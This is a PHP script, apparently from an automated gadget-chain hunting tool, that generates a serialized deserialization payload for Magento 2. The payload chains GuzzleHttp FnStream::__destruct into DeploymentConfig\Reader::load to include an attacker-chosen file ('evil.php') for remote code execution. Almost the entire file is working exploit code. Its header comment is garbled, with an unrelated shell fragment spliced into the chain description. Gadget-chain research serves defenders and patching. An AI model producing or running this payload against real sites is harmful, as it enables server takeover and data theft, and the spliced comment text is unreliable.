<?php
/**
 * PHP deserialization-chain payload generator
 * project: magento2  chain: rce-fnstream-include
 * chain: RCE-03: GuzzleHttp\Stream\FnStream::__destruct() -> call_user_func([$reader,'load']) -> Magento\Framework\App\DeploymentConfig\Reader::load() -> include $configFile set -u ROOT=$(cd "$(dirname "$0")/../.." && pwd) cd "$R
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_rce-fnstream-include.php > payload.ser
 */

namespace GuzzleHttp\Stream {
#[\AllowDynamicProperties]
class FnStream {
    public $methods;
    public $_fn_close;
}
}

namespace Magento\Framework\App\DeploymentConfig {
#[\AllowDynamicProperties]
class Reader {
    public $dirList;
    public $configFilePool;
    public $driverPool;
    public $files;
}
}

namespace Magento\Framework\App\Filesystem {
#[\AllowDynamicProperties]
class DirectoryList {
    public $root;
    public $directories;
}
}

namespace Magento\Framework\Filesystem {
#[\AllowDynamicProperties]
class DriverPool {
    public $types;
    public $pool;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('GuzzleHttp\\Stream\\FnStream'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00GuzzleHttp\\Stream\\FnStream\x00methods", "_fn_close"];
$v3 = [];
$v4 = (new \ReflectionClass('Magento\\Framework\\App\\DeploymentConfig\\Reader'))->newInstanceWithoutConstructor();
$v4->__props = ["\x00Magento\\Framework\\App\\DeploymentConfig\\Reader\x00dirList", "\x00Magento\\Framework\\App\\DeploymentConfig\\Reader\x00configFilePool", "\x00Magento\\Framework\\App\\DeploymentConfig\\Reader\x00driverPool", "\x00Magento\\Framework\\App\\DeploymentConfig\\Reader\x00files"];
$v5 = (new \ReflectionClass('Magento\\Framework\\App\\Filesystem\\DirectoryList'))->newInstanceWithoutConstructor();
$v5->__props = ["\x00Magento\\Framework\\Filesystem\\DirectoryList\x00root", "\x00Magento\\Framework\\Filesystem\\DirectoryList\x00directories"];
setp($v5, "root", "");
setp($v5, "directories", ["etc" => ["path" => "/data/phpggc-hunt/projects/magento2/exh/work/inc"]]);
setp($v4, "dirList", $v5);
setp($v4, "configFilePool", null);
$v11 = (new \ReflectionClass('Magento\\Framework\\Filesystem\\DriverPool'))->newInstanceWithoutConstructor();
$v11->__props = ["\x00*\x00types", "\x00Magento\\Framework\\Filesystem\\DriverPool\x00pool"];
setp($v11, "types", ["file" => "Magento\\Framework\\Filesystem\\Driver\\File", "http" => "Magento\\Framework\\Filesystem\\Driver\\Http", "https" => "Magento\\Framework\\Filesystem\\Driver\\Https", "compress.zlib" => "Magento\\Framework\\Filesystem\\Driver\\Zlib"]);
setp($v11, "pool", []);
setp($v4, "driverPool", $v11);
setp($v4, "files", [0 => "evil.php"]);
$v3[0] = $v4;
$v3[1] = "load";
setp($v1, "methods", ["close" => $v3]);
$v21 = [];
$v21[0] = $v4;
$v21[1] = "load";
setp($v1, "_fn_close", $v21);

echo hunt_ws($v1);
}
